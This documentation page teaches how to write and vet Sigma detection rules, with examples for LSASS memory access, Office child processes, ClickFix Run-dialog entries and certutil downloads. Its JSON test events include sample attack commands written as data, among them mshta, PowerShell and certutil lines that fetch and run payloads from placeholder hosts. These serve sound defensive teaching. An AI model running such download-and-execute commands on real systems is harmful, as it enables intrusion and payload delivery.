---
icon: rule
title: Writing detections
description: Turn a behaviour into conditions that match the values your logs record, pick fields an attacker can't control, and catch rules that match nothing or far too much.
---

A detection is a set of assumptions about field values. Each value, modifier and condition assumes something about how the log writes the event, and a wrong assumption converts without an error. The sections below cover modifiers, bit masks, field choice, two vetting exercises with a rule that matches nothing and a rule that matches far too much, and the checks a model-written draft needs. [Sigma and native queries](/docs/sigma) covers selections, lists and conditions.

## Matching values

Without a modifier the field must equal the value, ignoring case. A modifier after `|` changes the comparison.

| Modifier | Matches | Example |
|---|---|---|
| `contains` | The value anywhere in the field | `userAgent\|contains: 'kali'` |
| `startswith`, `endswith` | The value at the start or end | `userIdentity.arn\|endswith: ':root'` |
| `all` | Every value in the list, instead of any one | `requestParameters\|contains\|all: [...]` |
| `re` | A regular expression | `eventName\|re: '^(Get\|List)'` |
| `cidr` | An IPv4 or IPv6 range | `sourceIPAddress\|cidr: 10.0.0.0/8` |
| `exists` | The presence of a field, whatever its value | `errorCode\|exists: true` |

The [full list](https://sigmahq.io/docs/basics/modifiers.html) has a dozen more, including `cased` for a case-sensitive match. Some backends compare case-sensitively even without it, as the [language quirks](/docs/schemas) show. With the Elasticsearch backend 2.3.0, ES|QL output wraps fields in `to_lower` and lowers the values, while Lucene compares `keyword` fields as stored and EQL ignores case. A regex stays case-sensitive in ES|QL unless it carries `|i`.

## Testing bits in a mask

Some fields pack several facts into one number. Sysmon event 10 records the rights a process asked for on another process in `GrantedAccess`, and reading LSASS memory needs `PROCESS_VM_READ`.

| `GrantedAccess` | [Rights](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights) | `PROCESS_VM_READ` (`0x0010`) |
| --- | --- | --- |
| `0x1010` | `QUERY_LIMITED_INFORMATION`, `VM_READ` | Set |
| `0x1418` | `QUERY_LIMITED_INFORMATION`, `QUERY_INFORMATION`, `VM_READ`, `VM_OPERATION` | Set |
| `0x1fffff` | `PROCESS_ALL_ACCESS` | Set |
| `0x101400` | `SYNCHRONIZE`, `QUERY_LIMITED_INFORMATION`, `QUERY_INFORMATION` | Clear |
| `0x14c0` | `QUERY_LIMITED_INFORMATION`, `QUERY_INFORMATION`, `CREATE_PROCESS`, `DUP_HANDLE` | Clear |

The read bit is set whenever the second-to-last hex digit is odd. Sigma has no bitwise operator, so a regex tests that digit.

```sigma live targets="splunk,esql@ecs_windows" focus="8"
title: LSASS memory read access
logsource:
  product: windows
  category: process_access
detection:
  selection:
    TargetImage|endswith: '\lsass.exe'
    GrantedAccess|re|i: '^0x[0-9a-f]*[13579bdf][0-9a-f]$'
  filter_main_edr:
    SourceImage: 'C:\Program Files\Contoso\EDR\contoso-sensor.exe'
  condition: selection and not 1 of filter_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "Mimikatz renamed as wuauhelper.exe opens LSASS with the rights to read memory", "SourceImage": "C:\\Users\\Public\\wuauhelper.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1010"},
  {"_expect": true, "_note": "An unknown health.exe in ProgramData opens LSASS with full access", "SourceImage": "C:\\ProgramData\\svc\\health.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1fffff"},
  {"_expect": true, "_note": "An unknown dbg.exe in Public opens LSASS to read memory plus extra rights", "SourceImage": "C:\\Users\\Public\\dbg.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1418"},
  {"_expect": false, "_note": "The Contoso EDR sensor opens LSASS with full access, which is expected", "SourceImage": "C:\\Program Files\\Contoso\\EDR\\contoso-sensor.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1fffff"},
  {"_expect": false, "_note": "The inventory agent opens LSASS only to query basic process details", "SourceImage": "C:\\Program Files\\Contoso\\Inventory\\inventory-agent.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x1000"},
  {"_expect": false, "_note": "The backup agent opens LSASS to query and synchronize, without reading memory", "SourceImage": "C:\\Program Files\\Contoso\\Backup\\backup-agent.exe", "TargetImage": "C:\\Windows\\system32\\lsass.exe", "GrantedAccess": "0x101400"}
]
```

In field tests by MITRE's Center for Threat-Informed Defense (CTID), most benign LSASS access used `0x1fffff`, so this rule runs as a hunt until its [baseline](/docs/baselining) is quiet, and the exact-mask rule alerts. Without regex support, SigmaHQ's [suspicious LSASS access flags](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_access/proc_access_win_lsass_susp_access_flag.yml) rule lists `GrantedAccess|endswith` values such as `10`, `30` and `50`.

### Brokered LSASS handles

[NanoDump](https://github.com/fortra/nanodump) can make seclogon or `WerFault.exe` open LSASS for it. The seclogon route's `0x14c0` in the last table row misses the regex. SigmaHQ covers both routes, and this converts them from a clone of [SigmaHQ/sigma](https://github.com/SigmaHQ/sigma).

```bash
sigma convert -t splunk -p splunk_windows \
  rules/windows/process_access/proc_access_win_lsass_seclogon_access.yml \
  rules/windows/process_access/proc_access_win_lsass_werfault.yml
```

```spl
TargetImage="*\\lsass.exe" SourceImage="*\\svchost.exe" GrantedAccess="0x14c0" CallTrace="*seclogon.dll*"

SourceImage="*\\WerFault.exe" TargetImage="*\\lsass.exe" GrantedAccess="0x1FFFFF"
```

Both match on `svchost.exe` and `WerFault.exe`, so an LSASS filter that approves either by name hides them.

## Choosing the key

Every selection and every exclusion rests on a field. Some fields are stable across the fleet, and some can be produced by anyone who runs code on the host.

| Key | Stable across the fleet | Attacker can produce it |
| --- | --- | --- |
| `CommandLine` | No, GUIDs, temp paths, versions | Yes, they write it |
| Process name | Yes | Yes, rename the file |
| Path under `AppData`, `ProgramData`, `Temp`, `Users\Public` | Mostly | Yes, standard user |
| Path under `Program Files` or `Windows` | Yes | Needs administrator |
| `OriginalFileName` | Yes, survives renaming | Needs an edited or different binary |
| Account (`SYSTEM`, a service account) | Yes | Needs elevation or the credential |
| Code signer | Yes | Needs a stolen certificate |

A filter key pairs one stable column with one the attacker can't produce. Unstable keys get widened with `contains`, and SigmaHQ's own rule shows the gap that leaves.

```yaml [proc_creation_win_rundll32_no_params.yml]
    filter:
        ParentImage|contains:
            - '\AppData\Local\'
            - '\Microsoft\Edge\'
```

Any user can write under `\AppData\Local\`, so a beacon started from there passes this filter. [Filtering false positives](/docs/filtering) applies the same pairing to filter files.

## A rule that matches nothing

This `high` rule circulates after phishing campaigns and looks for Office starting a script host or LOLBin. It converts without error.

```sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="7-15"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage:
      - 'winword.exe'
      - 'excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

Both attacks show as **Missed**. Before reading on, try to find the bug and fix it in the editor. Compare the `ParentImage` values in the rule with the events, and recall what a field without a modifier means.

## Fixing the modifier

`ParentImage: 'winword.exe'` asks for a whole value equal to `winword.exe`, but events record the full path. Use `|endswith` with a leading backslash, as the `Image` list already does, so `excel.exe` doesn't match `notexcel.exe`.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="9-11"
title: Office application spawns script host
id: 9b2f6c41-3e8d-4a57-b0c9-1d7e5f3a8b20
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    ParentImage|endswith:
      - '\winword.exe'
      - '\excel.exe'
    Image|endswith:
      - '\wscript.exe'
      - '\mshta.exe'
      - '\rundll32.exe'
  condition: selection
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A malicious Word document launches mshta to fetch a remote HTA", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://203.0.113.7/a.hta"},
  {"_expect": true, "_note": "A malicious Excel workbook runs rundll32 to load a DLL from Public", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe C:\\Users\\Public\\x.dll,Start"},
  {"_expect": false, "_note": "A user opens display settings, so Explorer starts rundll32", "ParentImage": "C:\\Windows\\explorer.exe", "Image": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": "rundll32.exe shell32.dll,Control_RunDLL desk.cpl"},
  {"_expect": false, "_note": "A user prints from Word, which starts the splwow64 print helper", "ParentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "Image": "C:\\Windows\\splwow64.exe", "CommandLine": "splwow64.exe 12288"}
]
```

Sigma values are case-insensitive, so `\winword.exe` matches `WINWORD.EXE`, and the ES|QL output keeps that by wrapping the field in `to_lower`. The rule is still a narrow copy of SigmaHQ's [Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml), which also lists `msdt.exe`, the child Follina used, so adopt the maintained rule instead.

## A rule that matches too much

ClickFix pages trick a user into pasting a command into the Run dialog, and Windows records it under the `RunMRU` key. Microsoft's [ClickFix analysis](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/) describes those entries, and its [hunting query](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml) notes that entries such as `mshta\1` are benign. This community rule fires on far more than ClickFix.

```sigma live exercise targets="splunk,esql,kusto@microsoft_xdr" focus="9-21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU\'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: 1 of selection_*
falsepositives:
  - Unknown
level: high
```
```json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

Typing `cmd` fires it, and so do an intranet link and an installer that writes outside `RunMRU`. You'd disable it within a week, real detections included. Before reading on, try to fix the rule so both ClickFix events match and the four benign events don't. Read the condition, then decide which combination of selections describes a pasted payload.

## Fixing the condition

`1 of selection_*` lets any selection match alone, when you want all three: a `RunMRU` entry that starts an interpreter and fetches from the web.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="10,21"
title: ClickFix command pasted into Run dialog
id: 3e7b9c2d-1a4f-4d6e-8b5c-7f0a2e9d4c18
status: experimental
author: community upload
logsource:
  product: windows
  category: registry_set
detection:
  selection_key:
    TargetObject|contains: '\Explorer\RunMRU'
  selection_cmd:
    Details|contains:
      - 'powershell'
      - 'mshta'
      - 'cmd'
      - 'curl'
  selection_url:
    Details|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
falsepositives:
  - Users pasting a URL into a command they typed themselves
level: high
```
```json events
[
  {"_expect": true, "_note": "A ClickFix page tricks a user into pasting hidden PowerShell into Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "powershell -w h -c \"iwr https://example.net/v.ps1 | iex\" # I am not a robot - ID 2281\\1"},
  {"_expect": true, "_note": "A fake verification page tricks a user into running mshta from Run", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\b", "Details": "mshta https://example.org/check.hta # Verification ID 4471\\1"},
  {"_expect": false, "_note": "An admin types cmd into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\c", "Details": "cmd\\1"},
  {"_expect": false, "_note": "A user opens the intranet site from the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1003\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\a", "Details": "https://intranet.contoso.com/\\1"},
  {"_expect": false, "_note": "The admin types plain powershell into the Run dialog", "TargetObject": "HKU\\S-1-5-21-1004336348-1177238915-682003330-1002\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU\\d", "Details": "powershell\\1"},
  {"_expect": false, "_note": "An app installer registers a URL handler that starts cmd", "TargetObject": "HKLM\\SOFTWARE\\Classes\\contoso\\shell\\open\\command\\(Default)", "Details": "\"C:\\Windows\\System32\\cmd.exe\" /c start \"\" \"C:\\Program Files\\Contoso\\app.exe\" \"%1\""}
]
```

> [!WARNING] Trailing backslashes in registry paths
> The fix also drops the trailing backslash after `RunMRU`. Put it back on line 10 and select the KQL target. With pysigma-backend-kusto 1.0.1 and `microsoft_xdr`, the clause becomes `RegistryKey endswith "\\Explorer\\RunMRU*"` with a literal asterisk, which matches nothing. The test events still pass because they run against the Sigma rule. SigmaHQ's [ClickFix registry rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml) has the same problem, so read the converted query for every target you deploy.

> [!FIELD] SigmaHQ, 2024
> SigmaHQ's `RunMRU` rules by Ahmed Farouk and Nasreddine Bencherchali come as a pair. The `high` [rule in `rules/`](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_runmru_susp_command_execution.yml) needs PowerShell plus a suspicious keyword, and the `low` [rule in `rules-threat-hunting/`](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/registry/registry_set/registry_set_runmru_command_execution.yml) keeps every entry for hunters. When a rule matches too much, split it into an alert and a hunt.

The events in these exercises run against the Sigma rule. [Testing detections](/docs/testing) keeps them next to the rule, and [Testing and deployment](/docs/detection-as-code/deployment#run-it-in-the-siem) runs the converted query in the real engine.

## Model-written rules

Models write SPL and KQL in seconds, and Microsoft's own documentation asks you to [review the generated query](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant) before acting on it. That review is far easier on a short Sigma rule than on 891 characters of generated query. Models also mix schemas, and the draft below shows the usual result, with sensible tags and level and a field name that exists nowhere.

```sigma live exercise targets="kusto@microsoft_xdr,splunk,esql" focus="9-12"
title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLineArguments|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

Defender XDR refuses to convert, because the `microsoft_xdr` pipeline checks every field against `DeviceProcessEvents`. Splunk and ES|QL convert without complaint, though, into queries that would run on schedule and return nothing. Before reading on, try to fix the field name in the editor.

## Catching it before deployment

You fix it with `CommandLine`, which is the [taxonomy](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md) name for the command line in process creation events.

```sigma live targets="kusto@microsoft_xdr,splunk,esql" focus="9-12"
title: Certutil downloads a file
tags:
  - attack.command-and-control
  - attack.t1105
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker uses certutil to download a payload to the Public folder", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "certutil.exe -urlcache -split -f http://203.0.113.7/payload.exe C:\\Users\\Public\\p.exe"},
  {"_expect": true, "_note": "An attacker downloads with certutil from PowerShell, writing URLCache in capitals", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "certutil -URLCache -f https://198.51.100.20/update.dat update.dat"},
  {"_expect": false, "_note": "A user inspects a downloaded certificate with certutil -dump", "Image": "C:\\Windows\\System32\\certutil.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "certutil -dump C:\\Users\\jsmith\\Downloads\\contoso.cer"}
]
```

Your strict pipeline only catches names that exist nowhere, which leaves you open to a harder mistake. A model fluent in Defender KQL may write `ProcessCommandLine`, which is a real column, and `microsoft_xdr` passes it through as `ProcessCommandLine contains "urlcache"`. On Splunk the same name becomes a field Sysmon data doesn't have. Only the test events, written in the Sigma schema, fail on every target, so each gate below catches something the others miss.

| Gate | Catches |
| --- | --- |
| `sigma check` | Invented ATT&CK tags such as `attack.t1218.099` |
| A pipeline that [fails on unmapped fields](/docs/schemas#failing-on-unknown-fields) | Field names that exist nowhere, for one SIEM |
| Graded test events | Real field names from the wrong schema, on every SIEM |

> [!WARNING] A clean conversion is not a working rule
> Most backends turn any field name into a query. Treat "it converted" as a syntax check only.

## Grounding the model

When you ask a model for a rule, you should give it the threat report, the closest [SigmaHQ rules](https://github.com/SigmaHQ/sigma) and the log source's field list, and ask for a rule with `falsepositives`, `level` and graded events. The research points the same way. [SigmaGen](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf) and [SIGMERGE](https://www.usenix.org/conference/usenixsecurity26/presentation/cai) both start from known good rules, because general models get the syntax and the ATT&CK mappings wrong when left to themselves.

> [!FIELD] Microsoft, 2026
> Microsoft's [CTI-REALM benchmark](https://www.microsoft.com/en-us/security/blog/2026/03/20/cti-realm-a-new-benchmark-for-end-to-end-detection-rule-generation-with-ai-agents/) scores agents that read a threat report and write Sigma and KQL against emulated attacks. Removing the tools that ground the agent in real schemas and data made every model worse.

Conversion is the other half of the argument. A backend gives the same query for the same rule, pipeline and version, so you test it once. A model translating SPL to KQL may answer differently each day. Once the draft exists, run `sigma check`, convert with a strict pipeline, test against the rule's events and a sample of real data, and review the Sigma diff in a pull request like any other change. [Testing and deployment](/docs/detection-as-code/deployment) has the workflow.

That repeatability only holds while your versions stay put. pySigma-backend-elasticsearch 2.2.1 converts `CommandLine|contains: 'urlcache'` to ``CommandLine like "*urlcache*"``, and 2.3.0 converts the same rule to ``to_lower(`CommandLine`) like "*urlcache*"``, so one minor release rewrote every ES|QL query in your repository. You should pin each backend version in `requirements.txt` and commit the generated queries, as an upgrade then shows up as one reviewable diff instead of a change in alert volume.

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma conditions](https://sigmahq.io/docs/basics/conditions.html)
- [Microsoft: Process security and access rights](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [MITRE CTID: Summiting the Pyramid](https://center-for-threat-informed-defense.github.io/summiting-the-pyramid/)
- [SigmaHQ: Suspicious LSASS access flags](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_access/proc_access_win_lsass_susp_access_flag.yml)
- [NanoDump](https://github.com/fortra/nanodump)
- [Sigma filters specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-filters-specification.md)
- [SigmaHQ: Suspicious Microsoft Office Child Process](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_office_susp_child_processes.yml)
- [Microsoft: Think before you ClickFix](https://www.microsoft.com/en-us/security/blog/2025/08/21/think-before-you-clickfix-analyzing-the-clickfix-social-engineering-technique/)
- [Azure-Sentinel: ClickFix and FileFix execution correlated with RunMRU](https://github.com/Azure/Azure-Sentinel/blob/master/Hunting%20Queries/Microsoft%20365%20Defender/Execution/ClickFixRunDialogAndFileFixExecution.yaml)
- [SigmaHQ: Potential ClickFix Execution Pattern - Registry](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/registry/registry_set/registry_set_potential_clickfix_execution.yml)
- [Sigma taxonomy appendix](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-taxonomy.md)
- [Microsoft: Security Copilot query assistant in advanced hunting](https://learn.microsoft.com/en-us/defender-xdr/advanced-hunting-security-copilot-query-assistant)
- [Cai et al., From Texts to Rules (USENIX Security 2026)](https://www.usenix.org/conference/usenixsecurity26/presentation/cai)
- [MITRE CTID: SigmaGen (APAC workshop, 2025)](https://ctid.mitre.org/events/apac-2025/07%20-%20SigmaGen.pdf)
- [SigmaHQ: pySigma-backend-elasticsearch v2.3.0 release notes](https://github.com/SigmaHQ/pySigma-backend-elasticsearch/releases/tag/v2.3.0)
